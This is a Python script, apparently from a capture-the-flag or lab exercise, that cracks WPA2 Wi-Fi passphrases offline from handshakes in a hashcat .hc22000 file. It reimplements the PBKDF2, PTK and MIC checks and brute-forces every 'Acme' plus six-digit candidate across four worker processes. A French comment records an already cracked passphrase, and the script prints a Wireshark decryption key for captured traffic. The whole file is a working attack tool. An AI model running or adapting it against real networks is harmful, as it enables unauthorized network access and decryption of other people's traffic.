import glob
import hashlib
import hmac
import multiprocessing as mp
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from cryptography.hazmat.primitives import hashes

HASH_FILE = glob.glob("*.hc22000")[0]
SSID = b"Acme-WiFi"
SSID_HEX = SSID.hex()

def load_remaining_handshakes():
    hs = []
    with open(HASH_FILE, "r") as f:
        lines = [l.strip() for l in f if l.strip()]
    # On saute la ligne 0 (déjà cassée -> Acme619650) et on prend les lignes 1, 2, 3
    for idx, line in enumerate(lines):
        if idx == 0:
            continue
        fields = line.split("*")
        if len(fields) >= 8 and fields[1] == "02" and fields[5] == SSID_HEX:
            target_mic = bytes.fromhex(fields[2])
            ap_mac     = bytes.fromhex(fields[3])
            sta_mac    = bytes.fromhex(fields[4])
            anonce     = bytes.fromhex(fields[6])
            eapol      = bytes.fromhex(fields[7])
            snonce     = eapol[17:49]
            eapol_zero = eapol[:81] + (b"\x00" * 16) + eapol[97:]
            ptk_data   = min(ap_mac, sta_mac) + max(ap_mac, sta_mac) + min(anonce, snonce) + max(anonce, snonce)
            hs.append((fields[3], fields[4], target_mic, ptk_data, eapol_zero))
    return hs

def check_range(args):
    start, end, handshakes = args
    for i in range(start, end):
        passphrase = f"Acme{i:06d}".encode("ascii")
        kdf = PBKDF2HMAC(algorithm=hashes.SHA1(), length=32, salt=SSID, iterations=4096)
        pmk = kdf.derive(passphrase)
        for ap, sta, target_mic, ptk_data, eapol_zero in handshakes:
            kck = hmac.new(pmk, b"Pairwise key expansion\x00" + ptk_data + b"\x00", hashlib.sha1).digest()[:16]
            if hmac.new(kck, eapol_zero, hashlib.sha1).digest()[:16] == target_mic:
                return (passphrase.decode("ascii"), ap, sta)
    return None

if __name__ == "__main__":
    hs = load_remaining_handshakes()
    print(f"[+] Loaded {len(hs)} remaining handshake(s). Searching...", flush=True)
    chunks = [(i, i + 50000, hs) for i in range(0, 1000000, 50000)]
    with mp.Pool(4) as pool:
        for idx, res in enumerate(pool.imap_unordered(check_range, chunks), start=1):
            print(f"[*] Progress: {idx * 5}%...", flush=True)
            if res:
                pwd, ap, sta = res
                print(f"\n[SUCCESS] Wi-Fi Passphrase found : {pwd} (AP {ap} <-> STA {sta})", flush=True)
                print(f"[SUCCESS] Wireshark Decryption Key: {pwd}:{SSID.decode()}", flush=True)
                pool.terminate()
                break
